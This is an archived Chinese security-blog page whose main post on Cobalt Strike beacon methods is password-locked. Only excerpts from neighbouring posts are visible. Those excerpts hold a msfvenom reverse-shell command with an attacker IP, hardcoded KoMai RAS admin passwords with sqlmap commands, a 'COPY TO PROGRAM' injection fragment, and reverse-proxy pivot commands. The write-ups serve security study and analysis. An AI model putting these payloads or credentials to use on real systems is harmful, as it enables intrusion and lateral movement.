---
title: 记录一些CS上线手法
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/2e3.html
published_at: '2021-07-02'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags:
- 日常
summary: 有东西被加密了, 请输入密码查看.
license: 版权归原作者所有
content_hash: sha256:d4ab5f81d69fc446c6c6ac6718c5a1bea1ba5978601b80b13a854da8be3e1a29
---

> **原文标题**：记录一些CS上线手法
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/2e3.html>
> **发布日期**：2021-07-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

您好, 这里需要密码.

[日常](/tags/%E6%97%A5%E5%B8%B8/)

[![cover of previous post](./images/01.webp)

上一篇

zfaka注入分析

zfaka官方于7月11日发布了补丁，修复了一处sql注入，简单记录下分析过程 0x01补丁补丁显示修改了application/function/F_Network.php文件，该文件的getClientIP函数使用了网络上通用遍历XFF等header头获取真实IP的方法,但是获取完XFF后根据,截断获取第一个值后直接返回IP 0x02 分析全局搜索下调用该函数的位置，发现前台的application/modules/Product/controllers/Order.php文件和application/modules/Product/controllers/Query.php调用了该函数，对应功能为下单和订单查询功能 进一步确认后为application/modules/Product/controllers/Query.php第151行为存在漏洞的代码 0x03 动态调试对151行下断点进行调试 找到对应功能 成功断下，单步跟入 发现在application/library/Core/Model.php中的Where方法对orderid 、isdelete 、 ...](/p/1129.html "zfaka注入分析")[![cover of next post](./images/02.webp)

下一篇

科迈RAS 多个安全漏洞

应急时碰到的一套系统，简单记录下 0x01 硬编码问题科迈RAS4.0在安装时会创建2个管理员账户RAS_admin、RASCOM，这两个账户硬编码了2组密码， 账户名 密码 RASCOM 1A2b3C4d56. RAS_admin R1a2b3c4d56. 这就导致如果机器开了RDP，那么可以通过这两组帐密直接登录 0x02 SQL注入问题审计的时候发现这套源码通过COM组件形式调用的SQL语句，IDA里看到均为直接拼接，没有做过滤 Server/CmxCheckBind.php python3 sqlmap.py -u "http://10.100.100.133:8088/Server/CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5" --level 5 --risk 3 Server/CmxBindMachine.php python3 sqlmap.py -u "http://10.100.100.133:8088/Server/...](/p/87.html "科迈RAS 多个安全漏洞")

相关推荐

[![cover](./images/03.webp)

2025-03-17

OpsManager前台远程代码执行漏洞](/p/1bc3.html "OpsManager前台远程代码执行漏洞")[![cover](./images/04.webp)

2021-04-27

天擎部分漏洞

在某大型活动中捕获到了天擎（QAX Skylar）的几个0day，跟代码审了下 0x01 第一类活动期间在WAF上拦截到一枚注入，数据包如下 POST /api/upload_client_conf.json?mid=马赛克 HTTP/1.1Host: 马赛克User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36Accept-Encoding: gzip, deflateAccept: */*Connection: keep-aliveContent-Length: 128Content-Type: application/json{"summary": {"0": {"nickname": "cpu='1';CopY(sElEct 1)TO pRogRAM ...](/p/a062.html "天擎部分漏洞")[![cover](./images/05.webp)

2020-10-26

内存取证工具Volatility使用

记录下Volatility使用过程 环境 Parrot *1 Windows 2008*1 先生成个msf马子 msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.17.6 LPORT=4444 -a x64 -f exe -o /home/parrot/Desktop/1.exe 拷到Windows2008机器上运行后迁移进程 然后使用dumpit对内存做完整镜像 做好后的镜像大小取决于机器内存的大小，机器内存越大，镜像后的文件越大 拷回parrot，开始分析 分析命令如下 volatility -f /home/parrot/Desktop/WIN-L74K1LLT618-20250823-093248.raw --profile=Win7SP1x64 malfind查找疑似被注入的进程，这里应该先执行volatility -f /home/parrot/Desktop/WIN-L74K1LLT618-20250823-093248.raw imageinfo来确定使用配置文件的 ┌─[roo...](/p/8994.html "内存取证工具Volatility使用")[![cover](./images/06.webp)

2019-10-11

复盘从一个监控主机到核心路由沦陷

在对内网进行ms17-010扫描时，发现2台之前没有出现过且没有打补丁的主机，于是，尝试了一波 kali主机在扫描时发现2台之前没有出现过且没有打补丁的主机 尝试打了一波 然后种了个njrat 翻文件的时候发现了点配置文件 down下来解压后发现是交换机的配置文件，于是有了一个大胆的想法 查看了被控主机的网络连接后，发现一个地址无法ping通，TCP包也无法到达，推测做了ACL 于是在被控机上搭了earthworm做转发 本机执行ew -s rcsocks -l 本地代理端口 -e 远端连接端口 被控机执行ew -s rssocks -d 主控机IP -e 远端连接端口 然后开启proxifier的代理功能，成功访问了那个系统，但这不是主要目的 在咨询了好哥们后，他建议尝试搞搞交换机看看 在对10.2.66/24网段扫描后发现10.2.66.254开放了80和23端口，尝试xshell连接 成功使用huawei密码huawei@1234连接，继续翻上级路由 发现了10.2.20.1 继续telnet 继续翻 发现10.2.20.58 继续翻...](/p/aac0.html "复盘从一个监控主机到核心路由沦陷")[![cover](./images/07.webp)

2020-12-14

多级代理实验

内网渗透中经常碰到多个网段的机器不出网的情况，做一套试验环境来练习下多级代理 环境介绍以下环境均在VM16中搭建 LEDE x2.36 软路由 *1 网络：可出网，边界，IP 172.16.17.100 虚拟机配置：2C 4G 4网卡 Windows server 2019 *1 网络：可出网，DMZ，WEB机，IP 172.16.18.2 虚拟机配置：2C 2G 1网卡 Windows server 2016 *1 网络：不可出网，DMZ，IP 10.100.100.2 虚拟机配置：2C 2G 1网卡 Windows server 2008 R2*1 网络：不可出网，DMZ，IP 192.168.37.1 虚拟机配置：2C 2G 1网卡 Win10 *1 网络：通Win2019 虚机配置：4C8G 1网卡 拓扑图 攻击机配置 Win10 kali (parrot亦可) 过程LEDE配置安装好LEDE后配置接口如下 配置后状态如图 防火墙配置如下 DMZ规则 DMZ_WAN规则 端口转发规则LEDE防火墙新建端口转发规则 测试连通...](/p/3be9.html "多级代理实验")[![cover](./images/03.webp)

2020-03-13

还原JS Map文件

做项目时发现一个站点为前后分离的架构，翻了下发现了map文件，采用restore-source-tree还原时报错，记录下解决过程 安装先从git克隆到本地 git clone https://github.com/laysent/restore-source-tree.git 然后进入文件夹 npm install 这里建议挂个代理、VPN，国内很慢 这里在win下会报错 λ npm cinstall npm WARN deprecated [email protected]: � Thanks for using Babel: we recommend using babel-preset-env now: please read https://...](/p/17ec.html "还原JS Map文件")

---

评论

目录
